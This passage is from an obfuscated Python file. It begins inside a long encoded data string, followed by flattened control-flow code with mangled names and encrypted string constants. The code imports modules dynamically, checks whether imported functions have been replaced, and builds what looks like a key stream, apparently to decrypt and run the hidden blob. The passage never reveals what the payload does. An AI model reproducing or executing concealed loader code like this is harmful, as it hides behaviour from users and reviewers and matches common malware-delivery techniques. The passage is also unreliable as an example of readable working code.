gB4k8HmMC2"I"MP>fBH8hjL+H"/*96ZDObWF8U>U[bE%bTs:o&MW5Vp$eL`<.\\->(5,#5^:c>$#dqcs9_X%D/Q&&coU&brCb+3+oY#.brT%rOcj(lFZD01`(\'cRP@(JrkMot9$1)8Th2ZK.&<U</ugH5:^2p#8@b(@;KqU9M:N0rLk.&HRC;3Aa!)Vsf!!@eAH=kBG5J.k:Xjpr_P6XVm$"FB.PX>(U+5Ao5)):4lFER=YjDCfn^l;W4)F@&Rg!JuaG.dlKNCMS^<8`hQUjfqk6J#e*DrUC0`<![OGQHL<a`cN=]68qU%2HG6^T\'b)`,GKa#Mn6_f8m;q!W8fPSl8r5!.9H!3t"RqC*IRh#(_Y)0N!<DBFmA_mA\\t?5YZ.;;qe/pQ,jnN]5[Z)1XkBXo\'aPSY-1P`F=pO&oS]D:=q./^p%?IW&oG]c-_X3#Y8\'\\D_Fs\'=;PqBIk<A"^9%[NN</PG&*JVWkP2XFFuA`d5h`8q<$6C2s"NJj/1Ah4]O\'\\JREjU[qEb$*<LQF1snb=HV\\N#aPBHKF-LZ1IV!&lX4Ndlgom`U<Jd7cDS@8<3T)J-l3oHZV$6+n#pl#D,JQ64KA#kAJ`7s`D@2FARGru9gu_U;jM1BZ\'%+lXF(@8-[=KZl-Ggk(#S-f,\'o^$f%CbbZo!6<W,2[hbfQ(+QSMXcrBHX:oHbmNApu@37Fa5U!X^^F(ec3Xq(R,"9/\\pW:a.t13Pb-u]V3LPTQ:Whkm3BG<g))B16("F6YqCs<;9lErb&WX,K-+J7&:Bp$CS>s#hu.tTW`:Hk>jCY6D%bRp3f@7OZI@X"9u4fO2QaYiD$88P#$Skd3P*9Ho#?8_c7kc"MV6%*o$(/J#AM-2Z%UR1J6[4)5?mQf<IAA]mH#:Q8ni.cE0E3Y@^*Vn`=sJ&FB9d5TBr`,Lk:=c@Ta#?nIQG^SA[7ZXW2aii$nZ\'17:&k-kBTN.i\\=:(>8]3XmpgYK$GDqdmA"&,SMm7$*^/?$iDsOhl`r?+h8jrSbFP0<CgUVY5E[Olh-F2DR813mi7MjSObtYjSQb^!B+@CMHuWdPNJ<M,0=EU=5hB*7ha<<c?$t!Mj?\\JC0QT3r:r/78G^>4aaU]VNOr&JJe?o3,^^A5:>39;56/>fokR>N0tnroS9!EHQ[kV=&qGsVq\\oAZ,<^g0WXhO;AC/&Z1%754pAVekiPYX7Yg^.k<51/(tdC\'2ZuPq[a$&BIV^cI^UAq<F/E2Mah!F7:icT[kjkqKA\\*oVY8D*P+O2L*\'h1.RW^9<MduCt&`m^=]gH2XEhS<8cIOY,_.N5X]NY,NEZ-#oS)pE.II`hi!\'>lF\\"q!thE[[\\m6B*0+coL:rD=TZ*R07rZ._D`9(=r>iHpJ#frfk_rpX]Y`HK9(>14^bq@8AHRl.<F(qA/mt_mV9K4`lN0!M.(V!588u*T6O_R`/+NNqk0\'H-T0Vm4`A&<YJFQ^_i<e`(duc\'"[KGHujO7?qRT!OuY(Ar/6#9QQ!g1^5U@e_U%M+C[L*oC*"gop`Z\\g<9[DYh_e2dX:hmEo#LRi>e\'WV7G]t1U]25=A7ieM*Y<0%TSuj\'r3Me[XqRX"1qIM>!<g$4\\n&=T#<]3nQ35*\\OHs3_+R+KL9cTn)]B-d=_MF>FUE]]"gJ\\1",UJ59GQ[2`85\'2`.977t!\'bcn!X@jko#qTi4-O-ukrP374Y@*FS$;,[M[HderNQbf:jS[52fcjbE73soX0;e([-1L*D4i#ji+T!^]QnsjZoT&?)FR[VO>/,a.n+6h]nR(@j?b(k/o,(Lg%9580mdtZX6Drf&E>DE5Vr];lPWk0!&HcF:"GRZR"VBRIE0-TG3%*4&\'Rh\\/YHX)+Uki4B6P`YC*Nn55te>/Xto=$Hn<Gm[Rfh6E5qA7i@]p^7<bQfhMOi;[W5Ar/VUUW[$M(qAY,JVMU!+,/*6<O7GE]ZHj<W*cm31"PZYMS<$W%$VbU.H)Fk61]sE%W\\OR.R.4k!a/rObOiT8[m8b6)m;X/Xfs!\\cBDrd8A+[S0UJh+t\'Ilig>\\\\MMh<G3t6:Y18]K,O\\?e,YUYa6`u@P^\'A*hEW_+20_+Z7;+crTVso$D\\eMh/*S7ehlVnjpm6p(;OYGXb-$6JR&($"R39=-+9;cTQ?342I`/\\mN0uMQ4d[j[\'>E/]\'JJ`K$\',O%<Xs.#Z?9O"/n4#sdDgFo[QBAWq*EnI:Op&mPEs\\JFA>/*f4;HKS<FhY*rXG251,IhECF";Q,W61[%3n=k[.T:IMca@Y-gNDF)5CbM.*[CkO"!Min9cF?M=#r1mao2b7fH_L+[uRmgna\'BMgk;6TqH5mMEZN&o&\'dP.]0UO.cN98$_F>I>YgGDjT0g1K_ND(#HmEmh(f+88Ai%G.:3Wlo\'!.d$OVEhAtd&Y<8?K>nfTJ5692*Ytg_N9)]#[N:ZZ[@)F^0@=F=RBEM>2iB9:rod0^\\>u)@lgjo`SgTtnu@j\\T>j8AYGYF<At0S<&@JI6omV6lNnhc]Tac>qEE`p@#XR=D[Jq8=H;P6pZ!\'W5q<V47l_CQ*]1krq`k`K*UPW^d_E)AKDZf>[-K0oO!fC!>J.)Fbs%GKcO"^9<7sW%gcKm[1oe&<B9T^&hasL65?kCXo.74*(N&4Vq!E\'_Uad1Qn\\0Tl>G,LTeEpNJ&/E@GSBUe^I;".\'Mjm(GsiF8).4:p;Mpo?YoSX[CV9p;2@LFK`!tr-ka68Z]Pc.a$<mo6UVU+.<5@4?HOb>Yf5lM=%2q$>Y7:&^uMOY&d9fU.a/(71kS<O/?5R86TtZdJM2K^]2f<hMrX"F_0FqfHR6<:^4E2kpVMDs])6\\1bi-]P#a(E-2EU*H<5Qpr$LqPtLcS@f/dD`nIZ")U7V]3e8<B3&+*l2kVU9=#Z7BmlVbr!UIXM2GB/PLO\'7&=?k<M<2$dV8ZGe6n=Q7&GbJ9(0!A>pr%46\\b:lP@G8L-<$&:f=#!&MiuFDngg>%06Bq#5eHmU>+p/ri)@kRJE)*`\'\'[F%*+QI3g/h47qH>`:IZ22%H+Bspn;IQr-]Wfqe+(;G@T#V0u1Q8i[(`91mjNGVR(=hBf^`r31L;NMB028lVH8#6t)8I,d=Z14N@3jU-pl<MrGFXj%=N\',_HDtJ`dB0"OET2,O#]+eYe*\'9R/u%mpT#mE>P6FK#\'n+4HNC\\\\QZSXkJ"!N"9FrA>`=;NWQ8mrmaFbo)!&E,LD!EeJ.r<t$E%m)0u(k>f>Y.0?/uY*L`K"A]D]-!h0A6oO3H_r[!1\'k<qIbANK_>[cH<k,5#tF)"?FKh:#qbk=5%G>,;-I*h?t$QH6k\\\';kD:G.K[tJc>sI*YE,1;WT_?r-[ok0rYG#c39VU4hL)J^\\k2/3c?R[K:_Im6bdP(P"ZBf$\\stgY&ES.r<*=(&%XZiJjGM=g\'N/GA)=3+lgLk";ZE/&`L6oR*`dYMX7u2s\'iFsV$[TC-&DW_\'"X`5Jr_:i.b^>:Sc\'m`.u]\\Sr:kl06BDXWgMEG&A\'g\\puT5c/MP)&71l4/\'l^[YtDJ2jg6Yp;<nDKGn[K]W/Vg)uYXkY$!<L%7?oqpBD[6JuSNJrpDs6;RbsOeBG7Knf`q`Y!-B/WAnm:+,o#\']^W:p.AQu<--]<:<M3NA0%=U6C6WTrZ*/qQ%]R*h,$?0>5T\\V%W!%+7qatY&)P\\u[;\\sOQo@]MN8Wg@d7A\';#/6.(IrD>6!\'L(n$?^XERK#c@(1ggi]Q8o<OBC/o`;/)6BP/1dqpa>OK3bk3ZWq/H@s!!C<2lIC1HiJhoig9-&WY&isY`(nVK[R);Dg!s=OBrr0rL>=5K1G\'m"lb;=?$(7U#.@AJfP9D?=!IU<akifK;Sc1g%Ie+jYAoj1.;&6h7H:GO*,*ej([<kOrd6i!Sm6@*8g_r>!+dgh>lJd\\hD1FO`G9.gfF?1Od8u?f2)hGak(qfEZE4r\'oe9bWQjIFp\\6m]@Npj`?L,aA*8]b;&&Z.bJ"qL0N=e`\\kU90:F<K\\6(k/2E9=tPX]bs_&PVrUF50R;c5YDG8;b?$akoTa-Gb1\']jLHHC\']"ljB\\f.&BW5MQ;L=4l@E,-Omk0%.[%!=%u-h>\\bNP7o;E%h`DIV;\'4k8\\^r=<k)\\?C,-$$Vd?A$#*QtJ%$X9*/UtSQ*j:OL".^GrX:o"d8!mS\\"s\\UO%%%mQb\'b#h[QFnDFe_i\'%X$:(\'K-)IFKnq\\FP5BVe%h3XJl%LS!=(Q#=>)Ib>$X(LHbO5NnEuXPEKRaSP&3OF:Er+D]NjRnVqK?F#QPqifra4SRW-NHo&Gf7$Et@Uber/bL#g<gP<oXqsEk8;9R5A1N(,PnjiOe4@\\`kBgC%=nmpqLR4b`u%2XOP=+m]DhC\\e.n7-p+I%(,<g/WQ:#uqmRjVSNgj4-aI53,I*@HW1."paMD=P(./I_frM1eiZ4G><R*mKcV7#[CJ(7_C&eV"lGeh_Y#[A!8Pb6fC3tasDL96$RF+oo.+p4%51"<B^l5]+L8SNO*Ao*=QH&!6^Ttb(M!NV^@-f4Mn(=S?`1dXH6;d<%R"T%"Q+u"/sGY7j-Ts\\qN(S4id!1g?YB@C\\;j="&=(UD_t1QpBq@&,*.\'ScT6?So%saBN-YaRTtIRolugLN+6fTS%adaq=8k^a=F<"A%@j5n4%&P9@-#\\A6HidrUVpUIh.1K,0Wk+>C%F&c.59d!p^0rGe[SQ&lEC4hSU&59.B?"ON4R>;LQU7l"15%5_NaNTg@>mB#f";G$bu;.ruMXmWb7g#rZm#8SP2N`#FC0!db]VFAfciHBET6uO<-J4,a5doF$6T13a7"c%=V2AV9#c^m&hjCot;]:pf4B(!mlhY7,WA?nk7f2=2HNoXP?9WX"^mP#o0<#DC3rG@=QA;5.D"X5,n\'Y%0R3fYW`64b6BXiUAe=47Jgtm<h_h<UfRs+F](Sh#T2i$\\fh@[La9e2d0&mEAGSV!`O&/Yh45,4O(=Iu5\\TP"FZEgc<#^P*93N/lEgln%Ig*6j4bO<3"gGZe39L4R=O@&c8Rcb<EKQ,C6:`oJ98%/N)>WT"p=MU\'W?ia[%*\'I`.#E&B?(6rl-C/7heg]`\\Yo[3(\'X4f$lnF^1i#F(4\'GKTMNu2kLB!mWVq:=Nj+`/BRfW)]0=@.Y_Qr+#\'q/Z7%NYNn:N.@V1-d!kIo!*tf`5EBJ?8V`#``3puQJB.OhVoQ=rue`Kg?@r3l5I5U%j=Xpc!BsbRR\'p*_DW-lQD-IMl="n-_M:r-?:Z(%\\/jk.2J,X#ipTl@FZc1c4>9/>0>BEtl!2GO;D2B5dLo?N,Y7o@#cJf4HbR*&EaCGtGMEYaoE=VAGt"\\4Tk.u\\E+-JnM+Geu%L+AW\'C%8A9FF:8m^hLO%?WuPU/W/k:"$"0q&miN?lTS-)iYQK![Giok&(I$<\'Fl[?Tf,NC:,B##=VL"#h@;Y(-kJ1#C/8I9u2PSbs%5$I[f+/[\\?&fGnitsru+Ha/?RbJin+@T])>(?6+[7A1QhGWaBeY1#hk9P-a^LjTiic*%>\'?;ksml[g*OpPntZ6>Q,\\B[PpZL,$3&3)Ke.Mai8n/gB%>;#<FsL*!6:Rrn>[PB$AI:NHVqd]\\3CB8hrfLtj"W!JjlU69kQi[NFLK?nDO=s-]iRM:1gQ7]q5:g%q!<mk^#K5[6=MZO6sbq?*@2Pr&UJ9c-!(02DC7sG_F*cLK?=:_Y7Njmg7R4W!K>9_T<W@/^UB[R\\sep8`r6&X2`OGsdP97&/]!h,A,HD74dm*Y-D9c=#s3fpRu2[7TVci?BY5%->[=T]Tkk?eppoWG?9@@ZD`L\\DVq3lq*4WPu^>Dm-`8_f_E"9WobB%iBY\'iigLjiliEP/+K0=5X:R@E1FMu;;S:YVt&\'TY8!>[SR7]!5H@7196H7g=pCgKJunS5`Zd=@TUJhR.be^WG23N&na09JXg;+!XnZOS`Y8q2ll$?BJ1`Dof$:ld$Sq:A2>0[b_DtGA9;hK<lnsfP:(;1,8_=?6kp8jm:?HK\'q*pfLa4gQ+ES?iH"oKisBbMl!;Lo)P.L*aEH&U9o1rm*"+%d.Dj:!8J^8gk(DhE%*@eJl)u:o*$?@MY(4JKAP^E&#U$4@nm(c<j*^H?:hjh5CAHDSCpL2]Kf#qD\'j=tJDmtLZaWY3&<kDHo@0A[3V?g(,&koma>kY:`o>l.QJ<!2^*H/Zr5cR;5R2IoJU.\\1/^CsP=@><P0iRp(U5_p$m5(n$1.F=;-#]M!8XL6u94%ZE<]]ioNos.?8ff.6@ar\\URMdZHq5>tUPa*)$\'.o-FFXCCTbfl\'lo]d*&-3&$VJX^Y,4#@Q^n`;:SmMGdigMOspa?D[:UidXu\\T7d5V?o23Q/P<@ADul3r$8u5-7Ke8o37M#4OG`A!dQ@<ekC<o)\\)@u(nU&d;RsNFO,Yi=BPCSZV=`aOR/IZQ$e[o"$VC5<$3oi%I"i$Seh*mj-8OhPlCimkmn"+N1+lol\\<#7<sqUJHIP=@j=#EOTDJ<)$W+mo3!qL`YN?()LDSg;>("7f;%.aAu,-(:9\\i`pl[ckpAd(@9`%i\'!@k(ontQ8CXqrVC!K;&T2.%-fQ_cRPdWhnf46a>lmEK3-Ru?\'R!Lq+,2FKD+j8^>@V9!X5cPp/M;L.6-)2?VV(Ej:ng5g&[Ib\\@OCaK"V,(s*WjqFLVnF65iU?,kd_3l<TkXJi3<id3*f@p8m_!#D9oX\\`Q`Bg:A*6?U[jqin,(A]B;Bf_Vs17jaeXn<@T74(c[AqgOt!Ip$%6)Rbk*E-A@ohC/nLE/8cd7aAo9"BU[8ol0;%]r6oIqQRGO$)m#,I[nCE@?Dhs:@\\/LN#P9F:C7q+$0$HH\'5Rqng_JfcMSYTM^7!%2e\'rSM??H?`$[osC1,l4>bZg=4e;)`FS0GKTS3gH#\\q9q#:]<qLc8[Ad6g:m9mA\\G'
        llIllIl = llIllIl ^ ((lIlllIIIlIIlIIIl[0] ^ lIlllIIIlIIlIIIl[13]) + (lIlllIIIlIIlIIIl[0] & lIlllIIIlIIlIIIl[13]) * 2 ^ lIlllIIIlIIlIIIl[14]) * 23959 + 1753536
        continue
    if lIlllIIIlIIlIIIl[22] * 884563 + 2504731 == llIllIl:
        llIllIl = llIllIl ^ (lIlllIIIlIIlIIIl[20] ^ lIlllIIIlIIlIIIl[4]) * 199674 + -9639390
        continue
    if lIlllIIIlIIlIIIl[4] << 9 ^ lIlllIIIlIIlIIIl[7] ^ 5888582 == llIllIl:
        lIlIlIlllIlIllII = IIIIlll[lIIIIllll()['IlIIII'](b'?\x1e4\x15\xa6\x96a', b'%\xf7\xdd\x88')](lIIIIllll()['IlIIII'](b'\x01\xaf\xb5J\x8a\xa3\x81\xd4\xf3u\xc3b\xf1\x01\xf1\x14\x1dl\xcf_\x19\xe5\xd2l\xa3\x980\xdb\xcb\x12]\xc6\x94<\xddL2\xab\xbc\xa3\xefA?\x92Fq\xed', b'\xd2\xe8\xf4\xbd'), lIIIIllll()['IIllIllIIIIIIl'](b'\xbb\x81\x8d\xd4\x80\x82', b'+\xdc/%'))(lIIIIllll()['IIllIllIIIIIIl'](b'\xd6\x03\xb9\xe1\x82+', b'\xc04\xf2r'))
        llIllIl = llIllIl ^ (lIlllIIIlIIlIIIl[22] ^ lIlllIIIlIIlIIIl[12]) * 22424 + -2693329
        continue
    if lIlllIIIlIIlIIIl[14] * 16856 + 696484 == llIllIl:
        IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'\x7f\x8d~\xbb\xb6\xa4d', b'\xde\x96m[')](lIIIlllI, lIIIIllll()['IlIIII'](b'%9PI', b'\x93#\x8a"'))(lIlIIlIlIIII)
        break
    if lIlllIIIlIIlIIIl[2] * 605952 + -108143455 == llIllIl:
        lllllIlllIIl = IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'\x95t\x90J\x08\xa1\xb3\x159Q', b'\x17\xa8\xdc\x01')](lIIIIllll()['IIllIllIIIIIIl'](b' 0\xe4-\xa1\xb2', b';\x15\x93\x10'))
        llIllIl = llIllIl ^ ((lIlllIIIlIIlIIIl[11] | lIlllIIIlIIlIIIl[10]) - (lIlllIIIlIIlIIIl[11] & lIlllIIIlIIlIIIl[10])) * 43045 + -2526115
        continue
    if ((lIlllIIIlIIlIIIl[20] >> 5 & 1) << 0) + ((lIlllIIIlIIlIIIl[25] >> 4 & 1) << 1) + 4239033 == llIllIl:
        lIIIlllI = __import__(lIIIIllll()['IlIIII'](b'\xfe5i\xdf-\x89\xfc\x83', b'*\x924\xaf'))
        llIllIl = llIllIl ^ ((lIlllIIIlIIlIIIl[9] | lIlllIIIlIIlIIIl[2]) - (lIlllIIIlIIlIIIl[9] & lIlllIIIlIIlIIIl[2])) * 58768 + 2969009
        continue
    if (lIlllIIIlIIlIIIl[22] ^ lIlllIIIlIIlIIIl[22]) * 141683 + 8856779 == llIllIl:
        if IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'&v8\xe1', b'\xca\r\xd9\x8c')](IIIIlll[lIIIIllll()['IlIIII'](b'\xa4K\xb3\xa9\xf7>\xa6', b'\x0e\xf9\x02\x81')](lIIIlllI, lIIIIllll()['IIllIllIIIIIIl'](b'\xcd\x15\x0e;', b'\xde&n{'))) is not IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'X\xd1~\x9e', b"'\xc2\xc6\x90")](IIIIlll[lIIIIllll()['IlIIII'](b'>\xe7\x85', b'"\x7f<\xca')]) or IIIIlll[lIIIIllll()['IlIIII'](b'h\x17\x03h', b"\xff'\r\xe4")](IIIIlll[lIIIIllll()['IlIIII'](b'W\xec\x9e\x03dd\xe9', b"'dH\x1f")](lIIIlllI, lIIIIllll()['IIlIIIIIllllIllI'](b'\xb3\xd8\xa5\xcb\xaf\xd5;', b'\x03\x04\xe6\xb2'))) is not IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'\xf2\xad\xd9\xbb', b'1>\x8a-')](IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'\x88\x1e\xe8', b'\x8eUF\x81')]) or IIIIlll[lIIIIllll()['IlIIII'](b"'\x96\xeck", b'\xfeB\xdf\xf9')](IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'L(fAF\x04@', b'\x07\xb9\x1be')](lIIIlllI, lIIIIllll()['IlIIII'](b'/\xd0\xfcV\xcf\xad\x00g\x86\xb3', b'\xe1\x05\xc8,'))) is not IIIIlll[lIIIIllll()['IlIIII'](b'\x1b\xbeqs', b']g\xab\x18')](IIIIlll[lIIIIllll()['IlIIII'](b'%T\xb9', b'.\x13\x99{')]):
            lIIIlllI = lIlllIIIlIIlIIIl[24] * 1620 - lIlllIIIlIIlIIIl[15] * 58054 + 10119772
        llIllIl = llIllIl ^ lIlllIIIlIIlIIIl[20] * 12998 + lIlllIIIlIIlIIIl[1] * 6461 + 10457766
        continue
    if ((lIlllIIIlIIlIIIl[23] >> 1 & 1) << 14) + ((lIlllIIIlIIlIIIl[18] >> 6 & 1) << 17) + 9623411 == llIllIl:
        IllllllIIIlI = IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'\xcea\x0fu\xbcD\xb2', b'\xdf0\xbds')](IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'E1\xb28Z\x86/', b'\xe2/\xcd\xff')](llIllIIIIII, lIIIIllll()['IlIIII'](b'\xf67Z\xfa:\xf2', b'\x8a\x7fk\xe4'))(IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'\xd8\xf2]\xd9\xd8\xb0\xed', b'\xef\xea\x13\xcb')](__obfuscated_by__ + lIIIIllll()['IlIIII'](b'|', b' L<\xcf') + llllIIlIlII, lIIIIllll()['IIlIIIIIllllIllI'](b'K\xa7[\xbb\x00\xf4', b'\xa6\xa4K\x7f'))(lIIIIllll()['IIllIllIIIIIIl'](b'\x05\xeb:\xcb\x05', b'6\xc4\x91\xe6'))), lIIIIllll()['IlIIII'](b'\x92\xdaNs\x8e\x893gP', b'D&\xdf\xae'))()
        llIllIl = llIllIl ^ (lIlllIIIlIIlIIIl[2] << 10 ^ lIlllIIIlIIlIIIl[14] ^ 14013972)
        continue
    if ((lIlllIIIlIIlIIIl[13] ^ lIlllIIIlIIlIIIl[6]) + (lIlllIIIlIIlIIIl[13] & lIlllIIIlIIlIIIl[6]) * 2) * 44651 + -3188448 == llIllIl:

        def llIIIIIIllIIll(IIlIIIlIIlIlIllIII, lIlIlIllIIlllllIlIl):
            IlIllllIl = IlIlIl(lIlllIIIlIIlIIIl + IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'B\xd8\x91W\xe1\x16\xd2', b'\xfbJ$\xbe')](((lIlllIIIlIIlIIIl[22] | lIlllIIIlIIlIIIl[13]) - (lIlllIIIlIIlIIIl[22] & lIlllIIIlIIlIIIl[13])) * 43540 + 177393393068435340307048727640726799698, lIIIIllll()['IIllIllIIIIIIl'](b'\xa5\x1f\xbab\xaa9/\x1e', b'\x01\xcd$\xe4'))(((lIlllIIIlIIlIIIl[22] ^ lIlllIIIlIIlIIIl[28]) + (lIlllIIIlIIlIIIl[22] & lIlllIIIlIIlIIIl[28]) * 2) * 43536 + -8445968, lIIIIllll()['IIllIllIIIIIIl'](b'#\x1cp', b'\x16\x15\x11k')))
            IIIIIlIIlIlII = ((IlIllllIl[28] >> 1 & 1) << 21) + ((IlIllllIl[4] >> 4 & 1) << 1) + 7108497
            while IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'}\x80\x1c\x8f', b'\x8a!\x0c\xac', IlIllllIl)](((IlIllllIl[30] | IlIllllIl[11]) - (IlIllllIl[30] & IlIllllIl[11])) * 43174 + -4015181):
                if IIIIIlIIlIlII in (IlIllllIl[9] << 1 ^ IlIllllIl[25] ^ 2164309,):
                    IIIIIlIIlIlII = IIIIIlIIlIlII ^ IlIllllIl[0] * 9969 + IlIllllIl[16] * 13012 + 1073416
                    continue
                elif IIIIIlIIlIlII in (IlIllllIl[13] + IlIllllIl[16] + 4110365,):
                    return IIIIlll[lIIIIllll()['IIllIllIIIIIIl'](b'\xe5h>\x95\xe7', b'\xcf\xc7\x17\xc2', IlIllllIl)](lIIlIIIIllIlIIl[:IIlIIIlIIlIlIllIII])
                    break
                elif IIIIIlIIlIlII in (((IlIllllIl[15] | IlIllllIl[19]) - (IlIllllIl[15] & IlIllllIl[19])) * 55566 + 4183969,):
                    IIIIIlIIlIlII = IIIIIlIIlIlII ^ ((IlIllllIl[21] >> 7 & 1) << 23) + ((IlIllllIl[19] >> 1 & 1) << 24) + -6019652
                    continue
                elif IIIIIlIIlIlII in (((IlIllllIl[23] | IlIllllIl[2]) - (IlIllllIl[23] & IlIllllIl[2])) * 4458 + 6841017,):
                    lIIlIIIIllIlIIl = IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'ZV\xab\t\x1d\xa9\xb4V\xa4', b'\xd7 r\x10', IlIllllIl)]()
                    IIIIIlIIlIlII = IIIIIlIIlIlII ^ ((IlIllllIl[24] | IlIllllIl[21]) - (IlIllllIl[24] & IlIllllIl[21])) * 33646 + 424532
                    continue
                elif IIIIIlIIlIlII in (IlIllllIl[13] * 49929 + IlIllllIl[24] * 15129 + 910883,):
                    while IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'[\x81\xd4', b'\\5\x8b\xff', IlIllllIl)](lIIlIIIIllIlIIl) < IIlIIIlIIlIlIllIII:
                        lIIlIIIIllIlIIl += IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'\xefm\x1f5\xfa\xa0a', b'Y\xbc\x05\x92', IlIllllIl)](IIIIlll[lIIIIllll()['lIlIIlIllllllII'](b'\xd3qR"\xb7v\x9e', b"\xc79\x0c\xa4\x1fV\xb9\xdcyMZ\x1d\xa6'u\xe3", b'Y:\xb4\xbbk\xcf\xfe\xd1', IlIllllIl)](llIllIIIIII, lIIIIllll()['IIllIllIIIIIIl'](b"`}\xe4\xe0\xf2'", b'3f\x97\xf5', IlIllllIl))(lIlIlIllIIlllllIlIl + IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'g\x86;\xd5\xa1lf', b'+4\x9d\x0e', IlIllllIl)](IIIIIIIl, lIIIIllll()['lIlIIlIllllllII'](b'\xba\xc8Z\xfb\xaff\x82\x8f', b'\xc2\xa9p\xd6\xaf\x165W\rN\xf3\xd0\x02\xdc\x1c+', b'Y:\xb4\xbbk\xcf\xfe\xd0', IlIllllIl))(IlIllllIl[19] * 585829 + -67956156 if IlIllllIl[19] & 1 == 0 else IlIllllIl[23] * 573206 + 995808, lIIIIllll()['IIlIIIIIllllIllI'](b'JJ?', b'\xf8(\xbf\x83', IlIllllIl))), lIIIIllll()['IIllIllIIIIIIl'](b'\x93\xc1s\xbf\x9aB', b'\x1c.-\x9f', IlIllllIl))()
                        IIIIIIIl += ((IlIllllIl[8] | IlIllllIl[19]) - (IlIllllIl[8] & IlIllllIl[19])) * 24329 + -1921990
                    IIIIIlIIlIlII = IIIIIlIIlIlII ^ ((IlIllllIl[0] ^ IlIllllIl[13]) + (IlIllllIl[0] & IlIllllIl[13]) * 2 ^ IlIllllIl[5]) * 24685 + -2435877
                    continue
                elif IIIIIlIIlIlII in (((IlIllllIl[14] | IlIllllIl[31]) - (IlIllllIl[14] & IlIllllIl[31])) * 46466 + -1040943,):
                    IIIIIIIl = IlIllllIl[5] ** 2 * 330 + IlIllllIl[5] * 32462 + -17145488
                    IIIIIlIIlIlII = IIIIIlIIlIlII ^ (IlIllllIl[18] * 448984 + -12222549 if IlIllllIl[18] & 1 == 0 else IlIllllIl[15] * 370392 + 799592)
                    continue
        llIllIl = llIllIl ^ lIlllIIIlIIlIIIl[10] * 47511 - lIlllIIIlIIlIIIl[13] * 50604 + 6670646
        continue
    if (lIlllIIIlIIlIIIl[28] * 253148 + -44560881 if lIlllIIIlIIlIIIl[28] & 1 == 0 else lIlllIIIlIIlIIIl[13] * 106725 + 431099) == llIllIl:
        llIllIIIIII = IIIIlll[lIIIIllll()['IlIIII'](b'\xd6S\x89X\x10l\x9a\x9c\x93\xa0', b'/\xa8\xa2P')](lIIIIllll()['IIllIllIIIIIIl'](b'X\x9c\x16\x84\rAg', b'\xa6G\x8c\xa6'))
        llIllIl = llIllIl ^ lIlllIIIlIIlIIIl[12] * 736398 + -139341297
        continue
    if ((lIlllIIIlIIlIIIl[8] ^ lIlllIIIlIIlIIIl[22]) + (lIlllIIIlIIlIIIl[8] & lIlllIIIlIIlIIIl[22]) * 2 ^ lIlllIIIlIIlIIIl[15]) * 43934 + 1428614 == llIllIl:
        llIllIl = llIllIl ^ (lIlllIIIlIIlIIIl[20] * 546302 + -15173253 if lIlllIIIlIIlIIIl[20] & 1 == 1 else lIlllIIIlIIlIIIl[4] * 755487 + 552700)
        continue
    if ((lIlllIIIlIIlIIIl[9] | lIlllIIIlIIlIIIl[25]) - (lIlllIIIlIIlIIIl[9] & lIlllIIIlIIlIIIl[25])) * 58291 + -1192537 == llIllIl:
        llIIIIllIIll = IIIIlll[lIIIIllll()['IIlIIIIIllllIllI'](b'3\r\x05\xc2\xd3W\xd5\x17\x00\xd1', b'\x105\xf8\xaa')](lIIIIllll()['IIlIIIIIllllIllI'](b'\xe69\x8c', b'\xef\xf8\xea\xc0'))
        llIllIl = llIllIl ^ lIlllIIIlIIlIIIl[12] * 54066 - lIlllIIIlIIlIIIl[3] * 39183 + 10600951
        continue
